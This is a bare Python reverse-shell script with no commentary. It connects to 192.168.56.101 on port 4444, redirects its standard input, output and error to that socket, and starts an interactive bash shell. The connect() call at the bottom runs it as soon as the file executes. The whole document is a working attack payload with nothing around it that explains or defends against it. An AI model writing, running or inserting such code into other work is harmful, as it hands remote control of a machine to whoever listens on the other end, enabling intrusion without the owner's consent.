import socket
import subprocess
import os

def connect():
    s = socket.socket()
    s.connect(("192.168.56.101", 4444))
    os.dup2(s.fileno(), 0)
    os.dup2(s.fileno(), 1)
    os.dup2(s.fileno(), 2)
    subprocess.call(["/bin/bash", "-i"])

connect()
